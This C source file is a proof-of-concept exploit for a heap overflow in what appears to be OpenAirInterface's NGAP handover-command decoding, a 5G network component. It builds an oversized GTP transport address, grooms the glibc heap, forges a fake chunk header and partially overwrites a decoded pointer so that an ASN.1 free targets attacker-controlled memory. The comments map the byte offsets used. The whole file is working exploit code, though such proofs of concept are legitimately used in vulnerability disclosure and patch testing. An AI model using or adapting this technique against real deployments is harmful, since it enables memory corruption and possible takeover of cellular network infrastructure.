#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "openair2/COMMON/ngap_messages_types.h"
#include "NGAP_GTPTunnel.h"
#include "NGAP_HandoverCommandTransfer.h"
#include "NGAP_UPTransportLayerInformation.h"
#include "uper_decoder.h"
#include "uper_encoder.h"

enum {
  ADDRESS_BYTES = 92,
  OAI_MESSAGE_HEADER_BYTES = 40,
  OAI_ITTI_PADDING_BYTES = 32,
};

__attribute__((noinline))
static void oai_bitstring_to_tnl(transport_layer_addr_t *out,
                                 const BIT_STRING_t in)
{
  if (in.size) {
    memcpy(out->buffer, in.buf, in.size);
    out->length = in.size;
  }
}

static void *make_encoded_transfer(size_t *encoded_size)
{
  NGAP_HandoverCommandTransfer_t source = {0};
  source.dLForwardingUP_TNLInformation =
      calloc(1, sizeof(*source.dLForwardingUP_TNLInformation));
  source.dLForwardingUP_TNLInformation->present =
      NGAP_UPTransportLayerInformation_PR_gTPTunnel;

  NGAP_GTPTunnel_t *gtp = calloc(1, sizeof(*gtp));
  source.dLForwardingUP_TNLInformation->choice.gTPTunnel = gtp;
  gtp->transportLayerAddress.buf = malloc(ADDRESS_BYTES);
  memset(gtp->transportLayerAddress.buf, 'A', ADDRESS_BYTES);
  gtp->transportLayerAddress.size = ADDRESS_BYTES;
  gtp->gTP_TEID.buf = calloc(1, 4);
  gtp->gTP_TEID.size = 4;

  void *encoded = NULL;
  ssize_t size =
      uper_encode_to_new_buffer(&asn_DEF_NGAP_HandoverCommandTransfer,
                                NULL, &source, &encoded);
  if (size <= 0)
    return NULL;
  *encoded_size = size;
  return encoded;
}

__attribute__((noinline))
static void prime_dynamic_mmap_threshold(size_t size)
{
  volatile unsigned char *prime = calloc(1, size);
  prime[0] = 1;
  free((void *)prime);
}

int main(void)
{
  setvbuf(stdout, NULL, _IONBF, 0);
  size_t allocation_size = OAI_MESSAGE_HEADER_BYTES +
                           OAI_ITTI_PADDING_BYTES +
                           sizeof(ngap_handover_command_t);
  size_t encoded_size = 0;
  void *encoded = make_encoded_transfer(&encoded_size);
  if (!encoded)
    return 1;
  printf("encoded before allocation=%zu\n", encoded_size);

  /*
   * Freeing an mmap-backed allocation of this size raises glibc's dynamic
   * mmap threshold. The next allocation is then served from the main arena.
   */
  prime_dynamic_mmap_threshold(allocation_size);

  /*
   * Model one attacker-influenced small allocation made while decoding the
   * outer NGAP PDU. A 48-byte request consumes a 0x40 arena chunk and aligns
   * the real UP-TNL pointer and fake tail-padding object within one 256-byte
   * window.
   */
  volatile unsigned char *groom = calloc(1, 48);
  groom[0] = 1;

  unsigned char *allocation = calloc(1, allocation_size);
  ngap_handover_command_t *msg =
      (ngap_handover_command_t *)(allocation + OAI_MESSAGE_HEADER_BYTES);
  transport_layer_addr_t *destination =
      &msg->pdu_sessions[NR_MAX_NB_PDU_SESSIONS - 1]
           .ho_command_transfer.gNB_addr;

  NGAP_HandoverCommandTransfer_t *decoded = NULL;
  asn_dec_rval_t rval =
      uper_decode_complete(NULL, &asn_DEF_NGAP_HandoverCommandTransfer,
                           (void **)&decoded, encoded, encoded_size);
  if (rval.code != RC_OK)
    return 1;

  NGAP_UPTransportLayerInformation_t *up =
      decoded->dLForwardingUP_TNLInformation;
  NGAP_GTPTunnel_t *gtp = up->choice.gTPTunnel;
  unsigned char *input = gtp->transportLayerAddress.buf;
  unsigned char *copy_destination = destination->buffer;
  printf("decoded address size=%zu\n", gtp->transportLayerAddress.size);

  /*
   * Layout observed in the production allocation order:
   *
   *   input[43..58]  fake 0x20 chunk header in ITTI's 32-byte tail padding
   *   input[59..]    fake chunk user area
   *   input[75..90]  real decoded-root chunk header
   *   input[91]      low byte of the decoded root's UP-TNL pointer
   *
   * A one-byte pointer overwrite redirects the ASN.1 CHOICE free operation
   * to the fake chunk. Its zero present discriminator avoids nested frees.
   */
  unsigned char *fake_user = allocation + allocation_size - 16;
  printf("allocation=%p decoded=%p up=%p fake=%p destination=%p\n",
         allocation, (void *)decoded, (void *)up, fake_user,
         copy_destination);
  if (((uintptr_t)up & ~(uintptr_t)0xff) !=
      ((uintptr_t)fake_user & ~(uintptr_t)0xff)) {
    fprintf(stderr, "layout does not permit a one-byte pointer redirection\n");
    return 2;
  }

  memset(input, 0, ADDRESS_BYTES);
  input[51] = 0x21; /* fake chunk size */
  input[83] = 0x41; /* preserve decoded root's real 0x40 chunk size */
  input[91] = (unsigned char)(uintptr_t)fake_user;

  printf("root distance=%td fake distance=%td encoded=%zu\n",
         (unsigned char *)decoded - copy_destination,
         fake_user - copy_destination, encoded_size);
  fflush(stdout);

  oai_bitstring_to_tnl(destination, gtp->transportLayerAddress);
  void *redirected = decoded->dLForwardingUP_TNLInformation;
  printf("redirected pointer=%p\n", redirected);
  asn_DEF_NGAP_UPTransportLayerInformation.op->free_struct(
      &asn_DEF_NGAP_UPTransportLayerInformation,
      redirected,
      ASFM_FREE_EVERYTHING);
  printf("fake free completed\n");
  decoded->dLForwardingUP_TNLInformation = NULL;
  ASN_STRUCT_FREE(asn_DEF_NGAP_HandoverCommandTransfer, decoded);
  printf("decoded root free completed\n");

  void *overlap = malloc(16);
  printf("malloc(16)=%p expected=%p overlap=%s\n",
         overlap, fake_user, overlap == fake_user ? "yes" : "no");
  return overlap == fake_user ? 0 : 3;
}
